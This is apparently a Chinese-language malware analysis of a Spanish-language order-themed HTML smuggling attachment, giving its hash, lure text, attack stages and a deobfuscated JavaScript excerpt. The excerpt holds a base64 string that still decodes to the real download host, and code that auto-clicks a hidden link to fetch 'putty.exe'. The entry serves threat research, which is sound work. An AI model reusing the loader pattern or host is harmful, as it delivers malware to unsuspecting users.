# [sample] 西班牙语外贸订单规范 334KB 重度混淆 HTML 走私与远端可执行载荷下载样本（d9fab11c）

* **攻击类型**：其他用户行为诱骗（Web 西班牙语 B2B 商贸订单主题 HTML 走私下载器） · 利用 `334 KB` 含内联高清模糊 PNG 背景与 `obfuscator.io` 重度混淆脚本的单体 `.htm` 附件绕过邮件网关，页面加载后在本地解码隐藏链接并自动点击下载 `putty.exe`
* **活跃时间与地区**：2024-09-23 首次捕获（MalwareBazaar） · 面向西班牙语/拉美 B2B 外贸采购与订单管理受众；原档案未披露具体受害机构数量与经济损失金额
* **涉事软件与样本**：
  * **样本形态与体积**：单体 `.htm` 附件（实测 `342,080` 字节 / 约 `334 KB`，内含约 `205,987` 字节、`1891 × 1038` 分辨率内联 Base64 PNG 背景图与 `65,119` 字节重度混淆脚本）
  * **页面伪装标题与触发标签**：`<title>Especificación del pedido y perfil de la empresa </title>`；隐藏触发链接 `<a id="downloadLink" href="" download="putty.exe" style="display:none;"></a>`
  * **恶意家族与归属**：`LatAm-B2B-HTMLSmuggling`
  * **解码后载荷下载链接（已去活）**：`hxxps://konetou-emarketing[.]com/esn/e[.]php`（经静态解混淆 `base64Url` 的 `atob` 结果实测还原；注：原旧档案曾提及巴西域标签 `desckvbrat[.]com[.]br`，但该域名未出现在本地实样字节内）
  * **SHA-256**：`d9fab11ca4564355df28e79295d53248b601e2bb117b6fdb9b972e07ba8b176b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/LatAm-B2B-HTMLSmuggling_d9fab11ca456_d9fab11ca4564355df28e79295d53248b601e2bb117b6fdb9b972e07ba8b176b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/LatAm-B2B-HTMLSmuggling_d9fab11ca4564355.htm`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：西班牙语外贸订单规范 `.htm` 附件邮件投递

* **行为序列与强迫交互**：
  1. 攻击者面向外贸采购及企业业务部门投递附带约 `334 KB` 单个 `.htm` 文件的商贸询盘/订单邮件，以“订单规范与公司简介”为业务主题提高收件人打开率，并借助纯 HTML 文本容器规避针对 `.exe`、`.zip` 的邮件网关拦截。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文原话（页面标题直接采用西班牙语商贸文件抬头）。

#### 阶段 2：浏览器本地渲染模糊文档背景与等待下载提示

* **行为序列与强迫交互**：
  1. 受害者在本地浏览器打开 `.htm` 文件后，页面铺满经 CSS 模糊处理的 `1891 × 1038` 内联 Base64 PNG 文档背景图，中央呈现加载旋转动画及西班牙语“请稍候，正在下载您的文档……”提示。
  2. 页面实际不含任何 `<form>` 或密码输入框，但在 DOM 中预先埋设了隐藏下载锚点 `<a id="downloadLink" href="" download="putty.exe" style="display:none;"></a>`。
* **真实诱骗原话 / 界面文案**：

> **【HTML 诱饵页初始界面文案（提取自本地实样源码）】**
> * `"Especificación del pedido y perfil de la empresa "`（西班牙语，网页 `<title>` 标签：“订单规范与公司简介”）
> * `"Espere mientras se descarga su documento...."`（西班牙语，页面加载状态文本 `.message`：“请稍候，正在下载您的文档……”）

#### 阶段 3：重度混淆 JS 解码远端 PHP 分发接口并自动触发可执行文件落盘

* **行为序列与强迫交互**：
  1. 页面底部的 `65,119` 字节 `obfuscator.io` 混淆脚本启动反调试保护（定时触发 `debugger` 循环并劫持 `console` 输出），通过旋转后的 `378` 元字符串数组拼接出 Base64 编码字符串 `base64Url`。
  2. 脚本调用 `atob(base64Url)` 在浏览器内存还原出真实下载地址 `hxxps://konetou-emarketing[.]com/esn/e[.]php`，随即将其写入隐藏标签 `#downloadLink` 的 `href` 属性并立即程序化触发 `.click()`，试图将远端返回载荷以 `putty.exe` 文件名直接落盘至用户下载目录。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增交互对话（自动下载通过隐藏 DOM 节点静默触发）。

#### 阶段 4：6 秒定时隐藏加载动画并诱导用户到下载目录手工运行

* **行为序列与强迫交互**：
  1. 脚本触发下载的同时设置 `6,000` 毫秒（`6` 秒）延时定时器；计时结束后隐藏 `.loader` 加载动画，并将 `.message` 文本更新为明确的操作引导，告知受害者“文档已下载，请到电脑中查找您的文档”，诱使其主动打开下载目录双击已落盘的可执行载荷。
  2. 静态边界说明：本地实样已完整证实前端诱骗话术、`putty.exe` 下载命名及 `hxxps://konetou-emarketing[.]com/esn/e[.]php` 外联接口；远端 PHP 脚本实际下发的二进制木马实体未包含在当前单文件样本中。
* **真实诱骗原话 / 界面文案**：

> **【6 秒后 DOM 动态更新引导文案（静态解混淆还原自本地实样）】**
> * `"El documento ha sido descargado. Ahora puede buscar su documento en su computadora."`（西班牙语，下载完成后 `.message` 提示：“文档已下载。现在您可以在计算机中查找您的文档。”）

---

### 真实样本静态逆向与代码对抗特征

* **内联大图膨胀体积与 `obfuscator.io` 控制流平坦化/反调试对抗**：
  * 文件体积主要由头部内嵌的 `205,987` 字节高清 PNG Base64 数据块与尾部 `65,119` 字节混淆 JS 构成；JS 部分包含多层代理函数跳转（`136` 个嵌套算术偏移包装器）、数组旋转自校验、`Function("return (function() {}.constructor(\"return this\")( ));")` 全局对象探测以及定时 `debugger` 反动态调试逻辑，实际业务逻辑仅集中在核心下载与延时提示两处：
```html
<!-- 本地实样 DOM 结构与关键隐藏下载锚点 -->
<title>Especificación del pedido y perfil de la empresa </title>
...
<div class="container">
    <div class="loader"></div>
    <p class="message">Espere mientras se descarga su documento....</p>
</div>
<a id="downloadLink" href="" download="putty.exe" style="display:none;"></a>
```
```javascript
// 静态还原旋转字符串数组（偏移 +33）后的核心触发与延时提示逻辑（地址已去活）
const base64Url = 'aHR0cHM6Ly9rb25ldG91LWVtYXJrZXRpbmcuY29tL2Vzbi9lLnBocA==';
const decodedUrl = atob(base64Url); // -> "hxxps://konetou-emarketing[.]com/esn/e[.]php"
document['getElementById']('downloadLink')['href'] = decodedUrl;
document['getElementById']('downloadLink')['click']();

setTimeout(() => {
    document['querySelector']('.loader')['style']['display'] = 'none';
    document['querySelector']('.message')['innerText'] =
        'El documento ha sido descargado. Ahora puede buscar su documento en su computadora.';
}, 6000);
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘 `.htm` 实样静态反混淆分析整理）。
* **真实下载样本**：
  * **来源池与元数据**：`live_malwarebazaar` · 家族 `LatAm-B2B-HTMLSmuggling` · 首次捕获 `2024-09-23`（注：原归档曾标注巴西域名标签 `desckvbrat[.]com[.]br`，本地实样解混淆实际检出 `hxxps://konetou-emarketing[.]com/esn/e[.]php`）
  * **SHA-256**：`d9fab11ca4564355df28e79295d53248b601e2bb117b6fdb9b972e07ba8b176b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/LatAm-B2B-HTMLSmuggling_d9fab11ca456_d9fab11ca4564355df28e79295d53248b601e2bb117b6fdb9b972e07ba8b176b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/LatAm-B2B-HTMLSmuggling_d9fab11ca4564355.htm`
  * **本地历史归档路径**：[d9fab11ca4564355df28e79295d53248b601e2bb117b6fdb9b972e07ba8b176b.htm](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d9fab11ca4564355/d9fab11ca4564355df28e79295d53248b601e2bb117b6fdb9b972e07ba8b176b.htm)
